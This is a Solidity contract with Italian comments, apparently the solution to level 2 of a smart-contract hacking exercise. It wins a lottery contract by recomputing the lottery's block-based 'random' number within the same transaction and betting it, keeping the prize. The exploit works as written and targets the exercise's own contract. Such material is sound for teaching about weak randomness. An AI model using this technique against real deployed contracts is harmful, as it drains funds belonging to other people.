// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

import {Lotteria} from "../../livelli/lotteria/Lotteria.sol";

/// @title Ladro della Lotteria (soluzione del livello 2)
/// @notice Vince la Lotteria al primo tentativo: calcola il numero estratto con la stessa formula
///         della Lotteria e lo gioca nella stessa transazione.
/// @dev Nella stessa transazione blockhash(block.number - 1) e block.timestamp sono uguali per
///      questo contratto e per la Lotteria; msg.sender, visto dalla Lotteria, è address(this).
///      Il premio resta in questo contratto.
contract LadroLotteria {
    /// @notice Calcola il numero che la Lotteria estrarrà e lo gioca subito.
    ///         Va chiamata con msg.value uguale alla PUNTATA della Lotteria.
    /// @param lotteria Lotteria da svuotare.
    function attacca(Lotteria lotteria) external payable {
        // Stessa formula della Lotteria: per lei msg.sender sarà questo contratto.
        uint256 estratto = uint256(keccak256(abi.encodePacked(
            blockhash(block.number - 1), block.timestamp, address(this)))) % 100;
        lotteria.gioca{value: msg.value}(estratto);
    }

    /// @notice Riceve il premio inviato dalla Lotteria.
    receive() external payable {}
}
